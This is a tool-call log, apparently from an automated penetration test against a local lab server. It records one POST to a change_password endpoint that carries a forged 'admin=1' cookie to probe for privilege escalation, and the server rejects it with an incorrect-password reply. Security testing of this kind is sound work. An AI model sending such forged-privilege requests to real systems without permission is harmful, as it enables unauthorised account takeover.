# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7
- **Identifier**: probe_cookie_admin
- **Call ID**: 3KsRCoF3dLl6cB9VoH5EimAYFat

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: PHPSESSID=05hfu50a6db14d8dtva2ribfcv; admin=1'
https: auto
method: POST
post-params: old_password=TestPass123456&new_password=NewTest123456
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32857/api/change_password.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32857/api/change_password.php)
[info] request packet (372 bytes):
POST /api/change_password.php HTTP/1.1
Host: 127.0.0.1:32857
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: PHPSESSID=05hfu50a6db14d8dtva2ribfcv; admin=1
Content-Type: application/x-www-form-urlencoded
Content-Length: 54

old_password=TestPass123456&new_password=NewTest123456
[info] remote 127.0.0.1:32857 is open
[info] dns: 190ns, connect: 221.891µs, server: 120.444795ms, total: 121.421395ms
[info] response: HTTP/1.1 200 OK (body size: 57)
[info] request packet [size:372] saved to /home/djx/yakit-projects/temp/http-request-4065722331.txt
[info] response packet [size:307] saved to /home/djx/yakit-projects/temp/http-response-72605969.txt
[info] response packet (307 bytes):
HTTP/1.1 200 OK
Date: Sat, 12 Dec 2026 17:22:44 GMT
Server: Apache/2.4.41 (Ubuntu)
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: application/json
Content-Length: 57


{"success":false,"message":"Old password is incorrect."}
``````````

## STDERR

(empty)
